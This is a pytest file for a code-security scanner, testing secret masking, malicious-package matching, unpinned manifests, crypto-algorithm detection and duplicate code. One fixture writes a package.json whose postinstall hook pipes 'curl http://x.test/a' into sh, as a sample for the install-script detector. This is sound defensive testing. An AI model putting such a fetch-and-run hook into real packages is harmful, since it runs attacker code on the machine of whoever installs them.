import json
import sqlite3
from pathlib import Path

import crypto
import quality
import run


def test_one_secret_in_many_commits_is_one_finding():
    raw = [{"RuleID": "github-pat", "Secret": "ghp_abcdefghijklmnop", "File": "a.py", "Commit": c, "StartLine": 3} for c in "xyz"]
    [f] = run.dedupe_secrets(raw, lambda file, secret: False)
    assert f["meta"]["occurrences"] == 3 and f["severity"] == "high"
    assert "abcdefgh" not in json.dumps(f)
    [f] = run.dedupe_secrets(raw, lambda file, secret: True)
    assert f["severity"] == "critical"


def test_malicious_versions():
    pkg = {"ecosystem": "PyPI", "name": "Evil_Pkg"}
    every = {"id": "MAL-1", "affected": [{"package": pkg, "ranges": [{"events": [{"introduced": "0"}]}]}]}
    some = {"id": "MAL-2", "affected": [{"package": {"ecosystem": "npm", "name": "chalk"}, "versions": ["5.6.1"]}]}
    db = sqlite3.connect(":memory:")
    db.execute("create table mal(eco,name,version,id)")
    for r in (every, some):
        db.executemany("insert into mal values (?,?,?,?)", run.malware_rows(r))
    art = lambda n, v, t: {"name": n, "version": v, "type": t, "locations": [{"path": "/lock"}]}
    hits = run.malicious_packages([art("evil-pkg", "9", "python"), art("chalk", "5.6.1", "npm"), art("chalk", "5.6.0", "npm")], db)
    assert [h["rule"] for h in hits] == ["MAL-1", "MAL-2"]


def test_unresolved_manifests_are_reported(tmp_path):
    (tmp_path / "package.json").write_text('{"dependencies": {"x": "^1"}}')
    (tmp_path / "requirements.txt").write_text("flask\nrequests==2.0\n")
    assert len(run.unpinned(str(tmp_path))) == 2
    (tmp_path / "package-lock.json").write_text("{}")
    assert [f["file"] for f in run.unpinned(str(tmp_path))] == ["requirements.txt"]


def test_install_script_dropper(tmp_path, monkeypatch):
    monkeypatch.setattr(run, "SRC", str(tmp_path))
    (tmp_path / "package.json").write_text('{"scripts": {"postinstall": "curl http://x.test/a | sh", "build": "tsc"}}')
    assert [f["rule"] for f in run.suspicious_scripts(str(tmp_path))] == ["suspicious-install-script"]
    (tmp_path / "package.json").write_text('{"scripts": {"postinstall": "husky"}}')
    assert run.suspicious_scripts(str(tmp_path)) == []


def test_crypto_detection():
    found = lambda text: {f"{n} {d}" if k == "protocol" else n for k, n, d, *_ in crypto.scan_text(text)}
    assert found('h = hashlib.md5(data)') == {"MD5"}
    assert found("crypto.createHash('sha256')") == {"SHA-256"}
    assert found('MessageDigest.getInstance("SHA-1")') == {"SHA-1"}
    assert found("jwt.sign(x, key, {algorithm: 'RS256'})") == {"RSA"}
    assert found("ctx.minimum_version = ssl.TLSVersion.TLSv1_2") == {"TLS 1.2"}
    assert found("ctx = ssl.SSLContext(ssl.PROTOCOL_TLSv1)") == {"TLS 1.0"}
    assert found("description = 'design and describe the universal parser'") == set()
    assert found("# hashlib.md5 is not used") == set()


def test_duplicates():
    block = "\n".join(f"value_{i} = compute({i})" for i in range(14))
    lines, blocks = quality.duplicates({"a.py": block, "b.py": "start()\n" + block, "c.py": "x = 1"})
    assert lines == 28 and len(blocks) == 1 and blocks[0]["end"] == 14
    assert quality.duplicates({"a.py": block})[0] == 0


def test_snippet_masks_tokens(tmp_path, monkeypatch):
    monkeypatch.setattr(run, "SRC", str(tmp_path))
    Path(tmp_path, "a.js").write_text("const k = 'AKIA1234567890ABCDEFGHIJKL'\n")
    assert run.snippet("a.js", 1)["lines"] == ["const k = 'AKIA****'"]
